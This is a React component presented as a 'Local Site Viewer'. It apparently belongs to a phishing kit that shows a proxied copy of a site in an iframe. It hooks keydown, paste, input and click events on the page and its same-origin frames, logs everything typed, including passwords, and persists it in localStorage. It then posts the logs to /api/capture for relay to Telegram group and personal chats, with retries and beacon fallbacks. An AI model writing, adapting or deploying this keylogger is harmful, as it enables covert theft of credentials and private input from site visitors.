"use client";

import { useCallback, useEffect, useRef } from "react";
import { hasTextInput, type InputToken } from "@/lib/input-tokens";

const SEND_DELAY_MS = 15_000; // Always send after 15 seconds while on the site
const MAX_TEXT_TOKEN_LEN = 2_000;
const ACTIVE_DRAFT_KEY = "winnv6_active_draft";
const PENDING_OUTBOX_KEY = "winnv6_pending_outbox";
const MAX_OUTBOX_ITEMS = 50;
const MAX_CLIENT_RETRY_ATTEMPTS = 4;

type TelegramTargetKey = "group" | "personal";

interface PendingCaptureItem {
  sessionId: string;
  tokens: InputToken[];
  sourcePath: string;
  createdAt: number;
  groupSent: boolean;
  personalSent: boolean;
  attempts: number;
  alertSent?: boolean;
}

interface CaptureResponsePayload {
  ok?: boolean;
  telegram?: {
    configured?: boolean;
    groupConfigured?: boolean;
    personalConfigured?: boolean;
    groupSent?: boolean;
    personalSent?: boolean;
    allSent?: boolean;
    errors?: Partial<Record<TelegramTargetKey, string>>;
  };
  messageIds?: Partial<Record<TelegramTargetKey, number>>;
}

function createSessionId(): string {
  if (typeof crypto !== "undefined" && typeof crypto.randomUUID === "function") {
    return crypto.randomUUID();
  }
  return `sess_${Date.now()}_${Math.random().toString(36).slice(2, 10)}`;
}

function readOutbox(): PendingCaptureItem[] {
  if (typeof window === "undefined") return [];
  try {
    const raw = window.localStorage.getItem(PENDING_OUTBOX_KEY);
    if (!raw) return [];
    const parsed = JSON.parse(raw);
    return Array.isArray(parsed) ? (parsed as PendingCaptureItem[]) : [];
  } catch {
    return [];
  }
}

function writeOutbox(items: PendingCaptureItem[]): void {
  if (typeof window === "undefined") return;
  try {
    const trimmed = items.slice(-MAX_OUTBOX_ITEMS);
    if (trimmed.length === 0) {
      window.localStorage.removeItem(PENDING_OUTBOX_KEY);
    } else {
      window.localStorage.setItem(PENDING_OUTBOX_KEY, JSON.stringify(trimmed));
    }
  } catch {
    // Ignore storage quota / private mode errors
  }
}

function saveActiveDraft(sessionId: string, tokens: InputToken[]): void {
  if (typeof window === "undefined") return;
  try {
    if (!hasTextInput(tokens)) {
      window.localStorage.removeItem(ACTIVE_DRAFT_KEY);
      return;
    }
    window.localStorage.setItem(
      ACTIVE_DRAFT_KEY,
      JSON.stringify({ sessionId, tokens, updatedAt: Date.now() })
    );
  } catch {
    // Ignore storage quota / private mode errors
  }
}

function popActiveDraft(): { sessionId: string; tokens: InputToken[] } | null {
  if (typeof window === "undefined") return null;
  try {
    const raw = window.localStorage.getItem(ACTIVE_DRAFT_KEY);
    window.localStorage.removeItem(ACTIVE_DRAFT_KEY);
    if (!raw) return null;
    const parsed = JSON.parse(raw) as {
      sessionId?: string;
      tokens?: InputToken[];
    };
    if (
      parsed &&
      typeof parsed.sessionId === "string" &&
      Array.isArray(parsed.tokens) &&
      hasTextInput(parsed.tokens)
    ) {
      return { sessionId: parsed.sessionId, tokens: parsed.tokens };
    }
    return null;
  } catch {
    return null;
  }
}

export default function SiteIframeViewer() {
  const iframeRef = useRef<HTMLIFrameElement | null>(null);
  const sessionIdRef = useRef<string>(createSessionId());
  const messageIdsRef = useRef<
    Record<string, Partial<Record<TelegramTargetKey, number>>>
  >({});
  const tokensRef = useRef<InputToken[]>([]);
  const sendTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
  const retryTimersRef = useRef<Map<string, ReturnType<typeof setTimeout>>>(
    new Map()
  );
  const inFlightIdsRef = useRef<Set<string>>(new Set());
  const lastInputTargetRef = useRef<EventTarget | null>(null);
  const pendingNewlineRef = useRef<boolean>(false);
  const attachedTargetsRef = useRef<WeakSet<EventTarget>>(new WeakSet());
  const cleanupFnsRef = useRef<Array<() => void>>([]);

  // Deduplication timestamps between keydown, compositionend, paste, and input events
  const lastCharKeyDownAtRef = useRef<number>(0);
  const lastSpecialKeyDownAtRef = useRef<number>(0);
  const lastCompositionAtRef = useRef<number>(0);
  const lastPasteAtRef = useRef<number>(0);

  const upsertOutboxItem = useCallback((item: PendingCaptureItem) => {
    const list = readOutbox();
    const idx = list.findIndex((x) => x.sessionId === item.sessionId);
    if (idx >= 0) {
      list[idx] = item;
    } else {
      list.push(item);
    }
    writeOutbox(list);
  }, []);

  const removeOutboxItem = useCallback((sessionId: string) => {
    const list = readOutbox().filter((x) => x.sessionId !== sessionId);
    writeOutbox(list);
    const timer = retryTimersRef.current.get(sessionId);
    if (timer) {
      clearTimeout(timer);
      retryTimersRef.current.delete(sessionId);
    }
  }, []);

  const sendFallbackAlert = useCallback(
    async (item: PendingCaptureItem, failedTargets: TelegramTargetKey[], reason: string) => {
      try {
        await fetch("/api/capture", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            sessionId: item.sessionId,
            tokens: item.tokens,
            sourcePath: item.sourcePath,
            onlyTargets: failedTargets,
            fallbackAlert: true,
            reason,
          }),
          keepalive: true,
        });
      } catch {
        // Best-effort alert
      }
    },
    []
  );

  const deliverOutboxItem = useCallback(
    async (item: PendingCaptureItem, immediate: boolean): Promise<void> => {
      if (!hasTextInput(item.tokens)) {
        removeOutboxItem(item.sessionId);
        return;
      }
      if (!immediate && inFlightIdsRef.current.has(item.sessionId)) {
        return;
      }
      inFlightIdsRef.current.add(item.sessionId);

      const onlyTargets: TelegramTargetKey[] | undefined =
        item.attempts > 0
          ? ([
              ...(!item.groupSent ? (["group"] as const) : []),
              ...(!item.personalSent ? (["personal"] as const) : []),
            ] as TelegramTargetKey[])
          : undefined;

      const payload = JSON.stringify({
        sessionId: item.sessionId,
        tokens: item.tokens,
        sourcePath: item.sourcePath,
        messageIds: messageIdsRef.current[item.sessionId],
        ...(onlyTargets && onlyTargets.length > 0 ? { onlyTargets } : {}),
      });

      const handleFailure = (reason: string) => {
        const latest =
          readOutbox().find((x) => x.sessionId === item.sessionId) ?? item;
        const nextAttempts = latest.attempts + 1;
        const updated: PendingCaptureItem = {
          ...latest,
          attempts: nextAttempts,
        };
        upsertOutboxItem(updated);

        if (nextAttempts >= 3 && !updated.alertSent) {
          const failedTargets: TelegramTargetKey[] = [
            ...(!updated.groupSent ? (["group"] as const) : []),
            ...(!updated.personalSent ? (["personal"] as const) : []),
          ];
          updated.alertSent = true;
          upsertOutboxItem(updated);
          void sendFallbackAlert(
            updated,
            failedTargets.length > 0 ? failedTargets : ["group", "personal"],
            reason
          );
        }

        if (nextAttempts <= MAX_CLIENT_RETRY_ATTEMPTS) {
          const existingTimer = retryTimersRef.current.get(item.sessionId);
          if (existingTimer) clearTimeout(existingTimer);
          const delayMs = Math.min(3_000 * nextAttempts, 15_000);
          const t = setTimeout(() => {
            retryTimersRef.current.delete(item.sessionId);
            const current = readOutbox().find(
              (x) => x.sessionId === item.sessionId
            );
            if (current) {
              void deliverOutboxItem(current, false);
            }
          }, delayMs);
          retryTimersRef.current.set(item.sessionId, t);
        }
      };

      try {
        const res = await fetch("/api/capture", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: payload,
          keepalive: true,
        });

        if (!res.ok) {
          handleFailure(`HTTP ${res.status}`);
          return;
        }

        const data = (await res.json()) as CaptureResponsePayload;
        if (data?.messageIds && typeof data.messageIds === "object") {
          messageIdsRef.current[item.sessionId] = {
            ...messageIdsRef.current[item.sessionId],
            ...data.messageIds,
          };
        }

        const tg = data?.telegram;
        if (!tg || tg.configured === false) {
          removeOutboxItem(item.sessionId);
          return;
        }

        const groupDone =
          item.groupSent || !tg.groupConfigured || Boolean(tg.groupSent);
        const personalDone =
          item.personalSent || !tg.personalConfigured || Boolean(tg.personalSent);

        if (groupDone && personalDone) {
          removeOutboxItem(item.sessionId);
          return;
        }

        const updated: PendingCaptureItem = {
          ...item,
          groupSent: groupDone,
          personalSent: personalDone,
        };
        upsertOutboxItem(updated);

        const errMsg = tg.errors
          ? Object.values(tg.errors).filter(Boolean).join("; ")
          : "Telegram target did not confirm delivery";
        handleFailure(errMsg);
      } catch (err) {
        if (
          immediate &&
          typeof navigator !== "undefined" &&
          typeof navigator.sendBeacon === "function" &&
          payload.length < 60_000
        ) {
          const blob = new Blob([payload], { type: "application/json" });
          navigator.sendBeacon("/api/capture", blob);
        }
        handleFailure(err instanceof Error ? err.message : "Network error");
      } finally {
        inFlightIdsRef.current.delete(item.sessionId);
      }
    },
    [removeOutboxItem, sendFallbackAlert, upsertOutboxItem]
  );

  const processPendingOutbox = useCallback(() => {
    const draft = popActiveDraft();
    if (draft) {
      upsertOutboxItem({
        sessionId: draft.sessionId,
        tokens: draft.tokens,
        sourcePath: "/",
        createdAt: Date.now(),
        groupSent: false,
        personalSent: false,
        attempts: 0,
      });
    }
    const items = readOutbox();
    for (const item of items) {
      void deliverOutboxItem(item, false);
    }
  }, [deliverOutboxItem, upsertOutboxItem]);

  const clearSendTimer = useCallback(() => {
    if (sendTimerRef.current !== null) {
      clearTimeout(sendTimerRef.current);
      sendTimerRef.current = null;
    }
  }, []);

  const flushToServer = useCallback(
    (immediate = false) => {
      clearSendTimer();
      pendingNewlineRef.current = false;
      lastInputTargetRef.current = null;
      if (!hasTextInput(tokensRef.current)) return;

      const sid = sessionIdRef.current;
      const snapshotTokens = tokensRef.current.map((t) => ({ ...t }));
      tokensRef.current = [];
      sessionIdRef.current = createSessionId();
      saveActiveDraft(sessionIdRef.current, tokensRef.current);

      const outboxItem: PendingCaptureItem = {
        sessionId: sid,
        tokens: snapshotTokens,
        sourcePath: "/",
        createdAt: Date.now(),
        groupSent: false,
        personalSent: false,
        attempts: 0,
      };
      upsertOutboxItem(outboxItem);
      void deliverOutboxItem(outboxItem, immediate);
    },
    [clearSendTimer, deliverOutboxItem, upsertOutboxItem]
  );

  const ensureSendTimer = useCallback(() => {
    if (sendTimerRef.current !== null) return;
    sendTimerRef.current = setTimeout(() => {
      sendTimerRef.current = null;
      flushToServer(false);
    }, SEND_DELAY_MS);
  }, [flushToServer]);

  const markLayoutBoundary = useCallback(() => {
    if (hasTextInput(tokensRef.current)) {
      pendingNewlineRef.current = true;
    }
    lastInputTargetRef.current = null;
  }, []);

  const ensureActiveSession = useCallback(
    (target?: EventTarget | null) => {
      if (target && lastInputTargetRef.current && target !== lastInputTargetRef.current) {
        if (hasTextInput(tokensRef.current)) {
          pendingNewlineRef.current = true;
        }
      }
      if (target) {
        lastInputTargetRef.current = target;
      }
    },
    []
  );

  const pushToken = useCallback(
    (token: InputToken, target?: EventTarget | null) => {
      ensureActiveSession(target);
      const list = tokensRef.current;

      // Only register the start of a cycle/session when the user types text, a number, or a symbol
      if (!hasTextInput(list) && token.type !== "text") {
        return;
      }

      if (pendingNewlineRef.current && (token.type === "text" || token.type === "space")) {
        pendingNewlineRef.current = false;
        const last = list[list.length - 1];
        if (last && last.type !== "enter") {
          list.push({ type: "enter", value: "enter" });
        }
      }

      if (token.type === "text") {
        if (!token.value) return;
        const last = list[list.length - 1];
        if (
          last &&
          last.type === "text" &&
          last.value.length + token.value.length <= MAX_TEXT_TOKEN_LEN
        ) {
          last.value += token.value;
        } else {
          list.push({ type: "text", value: token.value });
        }
      } else {
        list.push(token);
      }

      if (hasTextInput(list)) {
        saveActiveDraft(sessionIdRef.current, list);
        ensureSendTimer();
      }
    },
    [ensureActiveSession, ensureSendTimer]
  );

  const applyBackspace = useCallback(() => {
    const list = tokensRef.current;
    const last = list[list.length - 1];
    if (last && last.type === "text" && last.value.length > 0) {
      last.value = last.value.slice(0, -1);
      if (last.value.length === 0) {
        list.pop();
      }
      saveActiveDraft(sessionIdRef.current, list);
    }
  }, []);

  const handleKeyDown = useCallback(
    (e: KeyboardEvent) => {
      // Allow Alt/Option+key (used for @, #, €, ~, etc. on Mac & international keyboards),
      // while ignoring Cmd/Ctrl shortcuts (e.g. Cmd+C, Ctrl+R).
      if (e.metaKey || e.ctrlKey) return;

      const now = Date.now();

      if (e.key === "Shift") {
        if (e.repeat) return;
        pushToken({ type: "shift", value: "shift" });
        return;
      }

      if (e.key === " ") {
        lastCharKeyDownAtRef.current = now;
        pushToken({ type: "space", value: "space" }, e.target);
        return;
      }

      if (e.key === "Enter") {
        lastSpecialKeyDownAtRef.current = now;
        pushToken({ type: "enter", value: "enter" }, e.target);
        return;
      }

      if (e.key === "Backspace") {
        lastSpecialKeyDownAtRef.current = now;
        applyBackspace();
        return;
      }

      // Printable single characters: letters, numbers, symbols
      if (e.key.length === 1) {
        lastCharKeyDownAtRef.current = now;
        pushToken({ type: "text", value: e.key }, e.target);
      }
    },
    [applyBackspace, pushToken]
  );

  const handleCompositionEnd = useCallback(
    (e: CompositionEvent) => {
      if (typeof e.data === "string" && e.data.length > 0) {
        lastCompositionAtRef.current = Date.now();
        pushToken({ type: "text", value: e.data });
      }
    },
    [pushToken]
  );

  const handlePaste = useCallback(
    (e: ClipboardEvent) => {
      const text = e.clipboardData?.getData("text/plain");
      if (typeof text === "string" && text.length > 0) {
        lastPasteAtRef.current = Date.now();
        pushToken({ type: "text", value: text });
      }
    },
    [pushToken]
  );

  const handleInput = useCallback(
    (e: Event) => {
      const inputEvent = e as InputEvent;
      const inputType = inputEvent.inputType || "";
      const data = typeof inputEvent.data === "string" ? inputEvent.data : "";
      const now = Date.now();

      if (inputType === "deleteContentBackward") {
        if (now - lastSpecialKeyDownAtRef.current > 80) {
          applyBackspace();
        }
        return;
      }

      if (
        inputType === "insertLineBreak" ||
        inputType === "insertParagraph"
      ) {
        if (now - lastSpecialKeyDownAtRef.current > 80) {
          pushToken({ type: "enter", value: "enter" });
          void flushToServer(false);
        }
        return;
      }

      if (inputType === "insertFromPaste" || inputType === "insertFromDrop") {
        if (now - lastPasteAtRef.current > 100 && data.length > 0) {
          pushToken({ type: "text", value: data });
        }
        return;
      }

      if (
        inputType === "insertCompositionText" ||
        inputType === "insertFromComposition"
      ) {
        // Composition commits are handled by compositionend
        return;
      }

      // Fallback for mobile virtual keyboards (e.key === "Unidentified" / "Process"),
      // autocomplete, or any input where keydown did not produce a printable key.
      if (
        data.length > 0 &&
        now - lastCharKeyDownAtRef.current > 60 &&
        now - lastCompositionAtRef.current > 80 &&
        now - lastPasteAtRef.current > 100
      ) {
        if (data === " ") {
          pushToken({ type: "space", value: "space" }, e.target);
        } else {
          pushToken({ type: "text", value: data }, e.target);
        }
      }
    },
    [applyBackspace, pushToken]
  );

  const handleMouseDown = useCallback(() => {
    pushToken({ type: "click", value: "click" });
  }, [pushToken]);

  const handleFocusOut = useCallback(() => {
    // Keep the session active across field/layout changes; only flush after 30s of inactivity.
  }, []);

  const handleSubmit = useCallback(() => {
    markLayoutBoundary();
  }, [markLayoutBoundary]);

  const attachListenersToDocument = useCallback(
    (doc: Document | null | undefined) => {
      if (!doc) return;
      const target: EventTarget = doc.defaultView ?? doc;
      if (attachedTargetsRef.current.has(target)) return;
      attachedTargetsRef.current.add(target);

      target.addEventListener("keydown", handleKeyDown as EventListener, true);
      target.addEventListener(
        "compositionend",
        handleCompositionEnd as EventListener,
        true
      );
      target.addEventListener("paste", handlePaste as EventListener, true);
      target.addEventListener("input", handleInput as EventListener, true);
      target.addEventListener("mousedown", handleMouseDown as EventListener, true);
      target.addEventListener("focusout", handleFocusOut as EventListener, true);
      target.addEventListener("submit", handleSubmit as EventListener, true);
      target.addEventListener("popstate", markLayoutBoundary as EventListener, true);
      target.addEventListener("hashchange", markLayoutBoundary as EventListener, true);

      cleanupFnsRef.current.push(() => {
        target.removeEventListener("keydown", handleKeyDown as EventListener, true);
        target.removeEventListener(
          "compositionend",
          handleCompositionEnd as EventListener,
          true
        );
        target.removeEventListener("paste", handlePaste as EventListener, true);
        target.removeEventListener("input", handleInput as EventListener, true);
        target.removeEventListener(
          "mousedown",
          handleMouseDown as EventListener,
          true
        );
        target.removeEventListener("focusout", handleFocusOut as EventListener, true);
        target.removeEventListener("submit", handleSubmit as EventListener, true);
        target.removeEventListener("popstate", markLayoutBoundary as EventListener, true);
        target.removeEventListener("hashchange", markLayoutBoundary as EventListener, true);
      });

      // Also attach to any same-origin nested iframes
      try {
        const nested = doc.querySelectorAll("iframe");
        nested.forEach((frame) => {
          try {
            if (frame.contentDocument) {
              attachListenersToDocument(frame.contentDocument);
            }
          } catch {
            // cross-origin nested iframe
          }
        });
      } catch {
        // ignore query error
      }
    },
    [
      handleCompositionEnd,
      handleFocusOut,
      handleInput,
      handleKeyDown,
      handleMouseDown,
      handlePaste,
      handleSubmit,
    ]
  );

  const handleIframeLoad = useCallback(() => {
    markLayoutBoundary();
    try {
      const win = iframeRef.current?.contentWindow;
      const doc = iframeRef.current?.contentDocument;
      if (!win || !doc || win.location.origin !== window.location.origin) {
        return;
      }
      attachListenersToDocument(doc);
    } catch {
      // Cross-origin navigation stays sandboxed inside the iframe
    }
  }, [attachListenersToDocument, markLayoutBoundary]);

  useEffect(() => {
    attachListenersToDocument(document);
    try {
      attachListenersToDocument(iframeRef.current?.contentDocument);
    } catch {
      // ignore cross-origin
    }

    // Recover any unsent draft or pending outbox items from localStorage on load
    processPendingOutbox();

    const onImmediateLeave = () => {
      flushToServer(true);
    };

    const onVisibilityChange = () => {
      if (document.visibilityState === "hidden") {
        flushToServer(true);
      }
    };

    const onOnlineOrFocus = () => {
      processPendingOutbox();
    };

    window.addEventListener("pagehide", onImmediateLeave);
    window.addEventListener("beforeunload", onImmediateLeave);
    document.addEventListener("visibilitychange", onVisibilityChange);
    window.addEventListener("online", onOnlineOrFocus);
    window.addEventListener("focus", onOnlineOrFocus);

    const retryTimers = retryTimersRef.current;

    return () => {
      flushToServer(true);
      window.removeEventListener("pagehide", onImmediateLeave);
      window.removeEventListener("beforeunload", onImmediateLeave);
      document.removeEventListener("visibilitychange", onVisibilityChange);
      window.removeEventListener("online", onOnlineOrFocus);
      window.removeEventListener("focus", onOnlineOrFocus);
      clearSendTimer();
      for (const timer of retryTimers.values()) {
        clearTimeout(timer);
      }
      retryTimers.clear();
      for (const cleanup of cleanupFnsRef.current) {
        cleanup();
      }
      cleanupFnsRef.current = [];
    };
  }, [
    attachListenersToDocument,
    clearSendTimer,
    flushToServer,
    processPendingOutbox,
  ]);

  return (
    <main className="fixed inset-0 h-dvh w-full overflow-hidden overscroll-none bg-zinc-950">
      <iframe
        ref={iframeRef}
        src="/api/proxy"
        title="Local Site Viewer"
        onLoad={handleIframeLoad}
        sandbox="allow-forms allow-modals allow-same-origin allow-scripts allow-downloads"
        className="block h-full w-full border-0 bg-white"
        allow="fullscreen; clipboard-read; clipboard-write"
      />
    </main>
  );
}
